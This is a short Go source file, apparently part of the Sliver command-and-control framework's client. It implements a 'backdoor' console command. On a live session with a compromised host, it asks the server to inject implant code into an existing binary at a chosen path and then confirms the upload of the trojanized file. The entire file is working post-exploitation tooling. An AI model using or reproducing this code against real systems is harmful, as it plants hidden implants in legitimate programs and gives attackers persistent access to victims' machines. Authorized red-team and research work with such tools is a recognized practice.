package backdoor

import (
	"fmt"

	"github.com/bishopfox/sliver/client/console"
	"github.com/bishopfox/sliver/protobuf/clientpb"
	"github.com/spf13/cobra"
)

// BackdoorCmd - Command to inject implant code into an existing binary.
func BackdoorCmd(cmd *cobra.Command, con *console.SliverClient, args []string) {
	session := con.ActiveTarget.GetSessionInteractive()
	if session == nil {
		return
	}

	remoteFilePath := args[0]
	if remoteFilePath == "" {
		con.PrintErrorf("Please provide a remote file path. See `help backdoor` for more info")
		return
	}

	profileName, _ := cmd.Flags().GetString("profile")

	grpcCtx, cancel := con.GrpcContext(cmd)
	defer cancel()

	ctrl := make(chan bool)
	msg := fmt.Sprintf("Backdooring %s ...", remoteFilePath)
	con.SpinUntil(msg, ctrl)
	backdoor, err := con.Rpc.Backdoor(grpcCtx, &clientpb.BackdoorReq{
		FilePath:    remoteFilePath,
		ProfileName: profileName,
		Request:     con.ActiveTarget.Request(cmd),
	})
	ctrl <- true
	<-ctrl
	if err != nil {
		con.PrintErrorf("%s\n", err)
		return
	}

	if backdoor.Response != nil && backdoor.Response.Err != "" {
		con.PrintErrorf("%s\n", backdoor.Response.Err)
		return
	}

	con.PrintInfof("Uploaded backdoor'd binary to %s\n", remoteFilePath)
}
